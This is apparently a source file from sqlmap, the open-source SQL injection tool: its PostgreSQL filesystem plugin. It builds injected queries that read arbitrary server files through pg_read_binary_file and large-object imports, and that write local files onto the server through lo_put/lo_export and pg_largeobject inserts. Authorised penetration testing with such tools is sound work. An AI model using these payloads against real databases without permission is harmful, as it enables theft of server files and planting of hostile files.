#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import os

from lib.core.common import Backend
from lib.core.common import getSafeExString
from lib.core.common import isNoneValue
from lib.core.common import isNullValue
from lib.core.common import randomInt
from lib.core.compat import xrange
from lib.core.data import kb
from lib.core.data import logger
from lib.core.enums import CHARSET_TYPE
from lib.core.enums import EXPECTED
from lib.core.enums import FORK
from lib.core.exception import SqlmapUnsupportedFeatureException
from lib.core.settings import LOBLKSIZE
from lib.request import inject
from plugins.generic.filesystem import Filesystem as GenericFilesystem

class Filesystem(GenericFilesystem):
    def __init__(self):
        self.oid = None
        self.page = None

        GenericFilesystem.__init__(self)

    def stackedReadFile(self, remoteFile):
        # NOTE: UDFs are needed only if PG_READ_BINARY_FILE() can't be used (e.g. PostgreSQL < 9.1), while not available for PostgreSQL > 12
        retVal = self.nonStackedReadFile(remoteFile)

        if not retVal and not Backend.isFork(FORK.DUCKDB):
            try:
                self.initEnv()
                retVal = self.udfEvalCmd(cmd=remoteFile, udfName="sys_fileread")
            except SqlmapUnsupportedFeatureException as ex:
                logger.debug(getSafeExString(ex))

        return retVal

    def nonStackedReadFile(self, remoteFile):
        if not kb.bruteMode:
            infoMsg = "fetching file: '%s'" % remoteFile
            logger.info(infoMsg)

        if Backend.isFork(FORK.DUCKDB):
            return inject.getValue("(SELECT HEX(content) FROM READ_BLOB('%s'))" % remoteFile, charsetType=CHARSET_TYPE.HEXADECIMAL)

        # a superuser (or a member of the pg_read_server_files role on PostgreSQL >= 11) can read
        # files in-band via pg_read_binary_file(), so file reading does not require stacked queries
        retVal = inject.getValue("ENCODE(PG_READ_BINARY_FILE('%s'),'hex')" % remoteFile, charsetType=CHARSET_TYPE.HEXADECIMAL)

        if (isNoneValue(retVal) or isNullValue(retVal)) and not kb.bruteMode:
            retVal = self._loQuery("ENCODE(LO_GET(%d),'hex')", remoteFile, charsetType=CHARSET_TYPE.HEXADECIMAL)

        return retVal

    def _loEval(self, expression):
        # NOTE: functions with a side effect, usable inside of any (e.g. boolean-based blind) injection. Subquery is there to run it only once
        inject.getValue("(SELECT %s) IS NOT NULL" % expression, expected=EXPECTED.BOOL, charsetType=CHARSET_TYPE.BINARY, suppressOutput=True, expectingNone=True, resumeValue=False)

    def _loQuery(self, query, remoteFile, **kwargs):
        """
        Runs a query on a remote file imported as a large object. That way (PostgreSQL >= 9.4)
        there is no need for stacked queries, while (absolute) path can be anywhere (Note:
        PG_READ_BINARY_FILE() is restricted to the data directory on PostgreSQL < 11)
        """

        oid = randomInt()
        self._loEval("LO_IMPORT('%s',%d)" % (remoteFile, oid))

        try:
            return inject.getValue(query % oid, resumeValue=False, **kwargs)
        finally:
            self._loEval("LO_UNLINK(%d)" % oid)

    def nonStackedWriteFile(self, localFile, remoteFile, fileType, forceCheck=False):
        if Backend.isFork(FORK.DUCKDB):
            errMsg = "on DuckDB it is not possible to write files without stacked queries"
            raise SqlmapUnsupportedFeatureException(errMsg)

        with open(localFile, "rb") as f:
            content = f.read()

        oid = randomInt()
        chunkSize = 192

        self._loEval("LO_CREATE(%d)" % oid)

        try:
            for offset in xrange(0, len(content), chunkSize):
                chunk = self.fileContentEncode(content[offset:offset + chunkSize], "base64", True)[0]
                self._loEval("LO_PUT(%d,%d,DECODE(%s,'base64'))" % (oid, offset, chunk))

            debugMsg = "exporting the large object content to file '%s'" % remoteFile
            logger.debug(debugMsg)

            self._loEval("LO_EXPORT(%d,'%s')" % (oid, remoteFile))
        finally:
            self._loEval("LO_UNLINK(%d)" % oid)

        return self.askCheckWrittenFile(localFile, remoteFile, forceCheck)

    def unionWriteFile(self, localFile, remoteFile, fileType=None, forceCheck=False):
        errMsg = "PostgreSQL does not support file upload with UNION "
        errMsg += "query SQL injection technique"
        raise SqlmapUnsupportedFeatureException(errMsg)

    def stackedWriteFile(self, localFile, remoteFile, fileType, forceCheck=False):
        localFileSize = os.path.getsize(localFile)
        content = open(localFile, "rb").read()

        self.oid = randomInt()
        self.page = 0

        self.createSupportTbl(self.fileTblName, self.tblField, "text")

        debugMsg = "creating a new OID for a large object, which implicitly "
        debugMsg += "adds an entry in the large objects system table"
        logger.debug(debugMsg)

        # References:
        # https://www.postgresql.org/docs/8.3/interactive/largeobjects.html
        # https://www.postgresql.org/docs/8.3/interactive/lo-funcs.html

        inject.goStacked("SELECT lo_unlink(%d)" % self.oid)
        inject.goStacked("SELECT lo_create(%d)" % self.oid)
        inject.goStacked("DELETE FROM pg_largeobject WHERE loid=%d" % self.oid)

        for offset in xrange(0, localFileSize, LOBLKSIZE):
            fcEncodedList = self.fileContentEncode(content[offset:offset + LOBLKSIZE], "base64", False)
            sqlQueries = self.fileToSqlQueries(fcEncodedList)

            for sqlQuery in sqlQueries:
                inject.goStacked(sqlQuery)

            inject.goStacked("INSERT INTO pg_largeobject VALUES (%d, %d, DECODE((SELECT ARRAY_TO_STRING(ARRAY_AGG(%s), '') FROM %s), 'base64'))" % (self.oid, self.page, self.tblField, self.fileTblName))
            inject.goStacked("DELETE FROM %s" % self.fileTblName)

            self.page += 1

        debugMsg = "exporting the OID %s file content to " % fileType
        debugMsg += "file '%s'" % remoteFile
        logger.debug(debugMsg)

        inject.goStacked("SELECT lo_export(%d, '%s')" % (self.oid, remoteFile), silent=True)

        written = self.askCheckWrittenFile(localFile, remoteFile, forceCheck)

        inject.goStacked("SELECT lo_unlink(%d)" % self.oid)
        inject.goStacked("SELECT lo_unlink(CAST(%s AS OID)) FROM %s" % (self.tblField, self.fileTblName))  # Note: imported while checking the written file

        return written
